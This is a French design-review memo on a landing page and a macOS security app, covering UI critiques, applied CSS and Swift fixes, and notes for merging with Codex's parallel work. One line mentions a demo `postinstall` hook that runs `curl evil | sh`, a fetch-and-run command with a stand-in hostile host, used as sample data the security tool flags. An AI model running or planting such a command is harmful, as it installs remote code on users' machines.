# Revue de design : landing et app macOS (nuit 3)

Brouillon proposé par Nolann, à valider par l'équipe.

Fait avec le skill de design `impeccable` (critique puis finition) et son détecteur automatique. Captures dans
`docs/design-review/` : `before/` et `after/` pour la landing (desktop 1440 × 900 et mobile 375 × 812),
`app-before/` et `app-after/` pour l'app macOS.

Ce qui a été revu :

- `landing/` : la landing « My Quest » de `~/Coding/INVARIANT/landing/` (absente de git) dans son état de
  03:05. Le commit « Landing "My Quest" as found… » la garde telle quelle ; le commit suivant ne contient que
  mes corrections.
- **Attention :** vers 07:40, Codex a remplacé la landing du dossier vivant par une nouvelle version au nom
  d'INVARIANT (`invariant.css`, `en.html`, `sv.html`, `account/`, `assets/vector/`). Elle règle la question
  du nom soulevée plus bas. Mes corrections portent sur l'ancienne version : elles servent de retour pour la
  nouvelle (taille de la démo, lien texte–démo, taille des boutons), pas de patch à fusionner tel quel.
- `macos/` : la version **committée**. Pendant la nuit, Codex réécrivait `AccessView`, `ManagerView` et
  `WorkspaceView` dans le dossier vivant (modifiés à 03:21). Leur état ne compilait pas encore (types
  `WorkspaceSetup` et `WorkspaceReviewView` pas encore écrits), donc je n'ai pas pu l'évaluer ni le reprendre.
  Je n'ai touché qu'à `ActivityView.swift` et `DecisionDetail.swift`, que Codex ne modifiait pas.

## Landing

### Ce qui marche

- **Le hero.** Grande typo serrée, image de nuage à fond perdu, deux boutons clairs. On comprend en une phrase
  ce que fait le produit : « Le travail circule. Tu gardes la main. »
- **Le récit en trois scènes** (Accueil, Membre, Manager) avec une vraie démo cliquable : on peut essayer les
  trois décisions et voir où s'arrête le trajet. C'est la bonne idée de la page.
- **Le ton.** Phrases courtes, tutoiement cohérent, pas de jargon de sécurité. La page dit honnêtement que
  les données de démo sont fictives.
- **Le mouvement** respecte `prefers-reduced-motion`, et un bouton permet de le mettre en pause.
- Aucun débordement horizontal à 375 px (vérifié : `scrollWidth` = largeur de l'écran).

### Ce qui fait « ok sans plus », et pourquoi

1. **La démo était trop petite pour être lue.** Texte à 10–12 px dans la fenêtre de démo, nœuds du graphe
   serrés comme une maquette filaire, grande colonne vide à côté. C'est la partie qui doit convaincre, et
   c'était la moins travaillée.
2. **Le texte et la démo ne se répondaient pas.** On lisait l'étape 03 pendant que la démo montrait encore
   l'étape 02 (visible sur `before/landing-mobile-demo.jpg`). Rien n'indiquait l'étape active.
3. **Les boutons d'action étaient petits** (texte 14 px, ~44 px de haut) face à un titre de 120 px : le
   déséquilibre les faisait paraître secondaires.
4. **Une bande bleu marine vide sous l'image du seuil** (un `padding-bottom: 13 %` oublié).
5. **« Comment ça marche » ressemblait à un tableau** : trois lignes texte contre texte, sans repère visuel.
   Sur mobile, « Synchroniser » chevauchait son texte une fois des repères ajoutés (corrigé, voir plus bas).
6. **Petits signaux de gabarit** : numéros d'étape en police monospace « déguisée » en technique, lien de
   navigation « About us » en anglais au milieu d'une page en français, barres de défilement et curseur non
   assortis à la charte.

### À décider par l'équipe (non modifié)

- **Le nom.** La landing affiche « My Quest », l'app et la section téléchargement disent « INVARIANT ». Il
  faut un seul nom avant la démo.
- **La charte.** `assets/charte-v2` décrit un fond sombre (#080d19), ivoire, graphite et cobalt, avec
  « Control what syncs. ». La landing est claire, cobalt et blanc. Les deux sont réussies, mais elles ne
  racontent pas la même marque. J'ai gardé le monde de la landing et je n'ai pris de la charte que le
  cobalt et la coupe en biais du logo (repères des trois étapes).
- **Le sélecteur de scène** (Vague / Seuil / Horizon) en bas du hero ressemble à un outil d'exploration de
  design laissé visible. À retirer ou à assumer.
- **Space Grotesk** est signalée par le détecteur comme police très répandue. C'est un choix de marque : je
  ne l'ai pas changée.

### Corrections appliquées, par impact

| # | Correction | Fichiers |
|---|---|---|
| 1 | Démo agrandie : texte 13–16 px, panneaux de 400 px, nœuds du graphe plus grands et plus aérés, boutons de 40 px | `site.css` |
| 2 | Étape active liée à la démo : l'étape lue est en pleine opacité avec son numéro en cobalt, les autres s'estompent | `site.js` (1 ligne), `site.css` |
| 3 | Boutons d'action plus grands : 52 px de haut, texte 16 px | `site.css` |
| 4 | Bande vide sous l'image du seuil supprimée | `site.css` |
| 5 | « Comment ça marche » : repère en biais (coupe du logo) devant chaque étape, « Vérifier » en cobalt ; colonne de titres fixe pour que rien ne chevauche sur mobile | `site.css` |
| 6 | Numéros d'étape en Space Grotesk (chiffres tabulaires) au lieu du monospace ; « About us » → « À propos » ; barre de défilement, curseur et cases assortis au cobalt ; contour de focus arrondi | `site.css`, `index.html` |
| 7 | Régression évitée : le panneau « Accueil » restait affiché sur les autres scènes (mon `display: grid` écrasait l'attribut `hidden`) | `site.css` |
| 8 | Ombre ajoutée puis retirée sur les nœuds du graphe (signalée par le détecteur comme effet « IA ») | `site.css` |

Vérifié après corrections : desktop 1440 × 900 et mobile 375 × 812, les trois décisions de la démo, le
changement d'étape au défilement, aucun débordement horizontal.

### Détecteur `impeccable detect`

31 signalements. Ce qu'ils valent :

- **Police répandue** (Space Grotesk) : choix de marque, voir plus haut.
- **Image à opacité 0** (×2) : ce sont les scènes du hero cachées en attendant le sélecteur. Normal.
- **Padding serré** sur le hero, les sections et les lignes de liste : faux positifs (image à fond perdu,
  séparateurs fins voulus).
- **Bordure fine + ombre large** (×9) et **cartes imbriquées** (×4) : la fenêtre de démo imite une fenêtre
  d'app. Signalement fondé mais assumé ; j'ai retiré la seule ombre que j'avais ajoutée.
- **Lueur colorée** sur la page identité : à revoir par qui a fait `identite.html`.

## App macOS (Security Center)

Testée sur la démo (`synchack/scripts/demo.sh`, ports 18788 et 18102, dossier temporaire, données inventées,
**décisions du faux service**). Une copie de l'app, avec un autre identifiant, a servi aux captures pour ne
pas toucher l'app que Codex faisait tourner.

### Ce qui marche

- La structure en trois colonnes (filtres, liste, détail) est claire et native.
- Le détail sépare bien **politique** et **évaluation du risque**, avec la règle et le modèle en petit.
- L'honnêteté : « Mock decision service, no Prolog or model » en bas de la barre latérale.
- Les actions sensibles sont protégées : « Approve and publish » et « Emergency stop » demandent une
  confirmation, et l'arrêt d'urgence est bien un bouton destructif. (Dans mes premières captures, ils
  paraissaient gris : c'est l'apparence d'une fenêtre inactive, pas un défaut.)

### Ce qui fait « ok sans plus »

1. **Deux langues dans la même app.** Accueil en français (« Tes espaces de travail »), titre de fenêtre
   « Journal de sécurité », mais tout le journal est en anglais (« Sync activity », « Needs review »,
   « Change details »…). C'est le défaut le plus visible. Une partie des textes vient de
   `DecisionEvent.swift`, que je n'ai pas le droit de toucher : à faire en une fois par Codex.
2. **La liste ne disait pas qui.** Quatre lignes « app.ts » identiques ; il fallait ouvrir chaque ligne pour
   savoir si c'était alice ou admin.
3. **Le diff d'une revue était du texte brut.** Pour un `postinstall` qui lance `curl evil | sh`, rien
   n'attire l'œil sur la ligne ajoutée.
4. **Le badge « ALLOW » en majuscules monospace** fait « terminal » sans raison ; il répète le titre de la
   décision en moins lisible.
5. **L'image décorative en tête de chaque détail** prend ~150 px pour répéter le nom du fichier. À réduire
   ou retirer (non modifié : c'est l'identité visuelle choisie).
6. **En revue, le bouton mis en avant est « Approve and publish »**, même quand le changement est risqué. Pour
   un outil de sécurité, je proposerais de mettre « Reject » en avant quand l'évaluation n'est pas « Safe ».
   Non modifié : c'est une décision de produit.
7. L'écran d'accueil affiche « Le moteur SyncHack s'est arrêté au démarrage… » quand une autre instance
   tourne : message juste, mais il apparaît sur l'écran d'accueil sans action proposée.

### Corrections appliquées

| # | Correction | Fichier |
|---|---|---|
| 1 | Chaque ligne affiche le membre et l'heure (« alice · 07:44 ») | `ActivityView.swift` |
| 2 | Diff coloré : lignes ajoutées en vert, retirées en rouge (couleurs de la charte de statut) | `DecisionDetail.swift` |
| 3 | Badge de décision lisible (« Needs review », « Allowed »…) au lieu de « ALLOW » en monospace | `DecisionDetail.swift` |

`Host.swift` et `DecisionEvent.swift` n'ont pas changé. L'app compile (`macos/build-app.sh`) et fonctionne sur
la démo : les 7 vérifications de `demo.sh play` passent, et le journal affiche les 7 décisions
(captures `app-after/`).

## Pour fusionner avec le travail de Codex

- Landing : ne pas fusionner `landing/` par-dessus la nouvelle version de Codex. Garder la sienne, et
  reprendre à la main ce qui s'applique encore (liste « Corrections appliquées » ci-dessus). Mes changements
  sont visibles avec `git log -1 --grep "Design: landing review" -p -- landing`.
- App : `ActivityView.swift` et `DecisionDetail.swift` seulement. Si la nouvelle `WorkspaceReviewView` de
  Codex réutilise `DecisionDetail`, elle profitera du diff coloré.
